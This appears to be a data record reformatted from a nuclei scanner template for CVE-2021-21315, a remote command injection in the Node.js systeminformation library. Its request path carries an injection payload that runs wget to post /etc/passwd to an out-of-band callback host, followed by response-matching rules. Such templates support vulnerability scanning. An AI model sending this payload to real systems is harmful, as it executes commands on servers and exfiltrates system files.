# Slot: 0beaac328ddb70c6
## Domain
security/nuclei/high

## Invariant
Node.JS System Information Library <5.3.1 - Remote Command Injection

## Context
tags: cve, cve2021, nodejs, kev, systeminformation, node.js, vkev, vuln
cwe: CWE-78
provenance: nuclei-templates/http/cves/2021/CVE-2021-21315.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/api/getServices?name[]=$(wget%20--post-file%20/etc/passwd%20{{interactsh-url}})']

## Gate
- word part=body values=['wget --post-file /etc/passwd {{interactsh-url}}', 'name', 'running', 'pids'] cond=and
- word part=header values=['application/json'] cond=or
- status part=body values=[200] cond=or

## Embedding
9/P76CbxCgbxAxHuDvQG//f//wQHBgrx8BAJ/ATVAe72+fjzDfT8DhcJ7wUG+P39B/QC6gAHCfgTAgMM+wPUDg4Q+vT3+vwR/xcKAPr/D/H28gb8AAf6FiIF7fIiBt0RG/bvf+0D5/MX/vDrBQj9A/3tAPELDPj+EQcY/x8TCBwFEgkU/wALBQb1DgD2/vv88xLrDfPyCyfsG/EBCQkGCvT7AS393f0RDffv+gDu+/T5EgIH8wD6FhMC6QIICOL1+/cFBvL+De8vB/oV2v/z8/357hAT/uX75hASBO4P75MHAf7w/Qn09AQQD/nZ/AAW3vMM9/j9+gAKMgQA9AUOCOIB9/MXAAjz/QLgFO3x/Bn2ABgCBQ399Pf/CQzz6uAS+w/4HfPyMgIDEQ/vCfcCAe8FCPr9+QYT8vP3+esZAqT9CwkE+Qnd4wb/FPgO9xYd4QbsDwo/EvMO8iMJBe0KCgoJBwL7///uCg8BAuwA4hf39wMD+hwKDPnlAAfzChf1

## Metadata
- source: marked
- severity: high
